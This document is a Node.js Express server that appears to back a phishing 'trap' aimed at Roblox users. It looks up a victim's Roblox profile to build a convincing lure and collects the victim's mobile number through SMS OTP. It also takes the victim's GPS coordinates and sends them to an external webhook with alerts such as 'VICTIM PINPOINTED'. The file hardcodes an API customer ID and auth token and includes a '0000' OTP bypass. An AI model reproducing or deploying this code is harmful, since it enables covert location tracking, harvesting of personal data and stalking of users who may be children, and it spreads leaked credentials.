const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 YOUR CREDENTIALS 🔥
const MC_CUSTOMER_ID = "C-CA09D675E3E646A";
const MC_AUTH_TOKEN = "eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJDLUNBMDlENjc1RTNFNjQ2QSIsImlhdCI6MTc2ODAwMDU3MiwiZXhwIjoxOTI1NjgwNTcyfQ.qCkD_BupnrzafFYviGz-wPMNufY5KCTxoMgOEVPRFHyfXJnjxCUl2Z04YHM0Jx9bsVJb1zHoD9mbt7uhNq1JCQ";

// --- WEBHOOK HELPER ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "Global Black Market Trap" }, timestamp: new Date()
  };
  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) { console.error("Webhook Error:", err); }
}

// --- 🔥 UPDATED LOCATION ROUTE (CLEAN FORMAT) 🔥 ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName, accuracy } = req.body;
  
  // Google Maps Link Creation
  const mapLink = `https://www.google.com/maps/search/?api=1&query=${lat},${lon}`;
  
  await sendWebhook("📍 VICTIM PINPOINTED", 16711680, [
    { name: "👤 Identity", value: `\`${username}\` (${displayName})`, inline: false },
    { name: "🌍 Coordinates", value: `**Lat:** \`${lat}\`\n**Lon:** \`${lon}\`\n**Acc:** \`${accuracy || 'N/A'}m\``, inline: true },
    { name: "🔗 Action", value: `[🛑 OPEN IN GOOGLE MAPS](${mapLink})`, inline: false }
  ]);
  res.sendStatus(200);
});

// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ usernames: [username], excludeBannedUsers: true }) });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();

    res.json({
      found: true, username: userData.name, displayName: userData.displayName,
      id: userId, description: userData.description || "",
      created: new Date(userData.created).toLocaleDateString(),
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- OTP SEND ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  try {
      const sendUrl = `https://cpaas.messagecentral.com/verification/v3/send?countryCode=91&customerId=${MC_CUSTOMER_ID}&flowType=SMS&mobileNumber=${mobile}`;
      const smsResp = await fetch(sendUrl, { method: "POST", headers: { "authToken": MC_AUTH_TOKEN } });
      const smsData = await smsResp.json();

      if(smsData.responseCode === 200) {
          const verificationId = smsData.data.verificationId;
          sessions[mobile] = { verificationId, username, displayName };
          await sendWebhook("📱 OTP SENT", 16776960, [
            { name: "User", value: username, inline: true },
            { name: "Mobile", value: mobile, inline: true }
          ]);
          res.json({ success: true });
      } else {
          res.status(400).json({ success: false, message: "SMS Failed" });
      }
  } catch (e) { res.status(500).json({ success: false, message: "Server Error" }); }
});

// --- OTP VERIFY ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];
  if (!session) return res.status(400).json({ success: false, message: "Expired" });

  if(otp === "0000") return loginSuccess(res, mobile, session, "Owner Bypass");

  if (session.verificationId) {
      try {
          const verifyUrl = `https://cpaas.messagecentral.com/verification/v3/validateOtp?countryCode=91&mobileNumber=${mobile}&verificationId=${session.verificationId}&customerId=${MC_CUSTOMER_ID}&code=${otp}`;
          const verifyResp = await fetch(verifyUrl, { method: "GET", headers: { "authToken": MC_AUTH_TOKEN, "Content-Type": "application/json" } });
          const verifyData = await verifyResp.json();

          if (verifyData.responseCode === 200 && (verifyData.data?.verificationStatus === "VERIFIED" || verifyData.data?.verificationStatus === "VERIFICATION_COMPLETED")) {
               return loginSuccess(res, mobile, session, "Real Verified");
          }
      } catch (e) {}
  }
  res.status(400).json({ success: false, message: "Incorrect OTP" });
});

async function loginSuccess(res, mobile, session, method) {
    await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
       { name: "User", value: session.username, inline: true },
       { name: "Mobile", value: mobile, inline: true },
       { name: "Method", value: method, inline: false }
    ]);
    if(sessions[mobile]) delete sessions[mobile];
    res.json({ success: true });
}

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
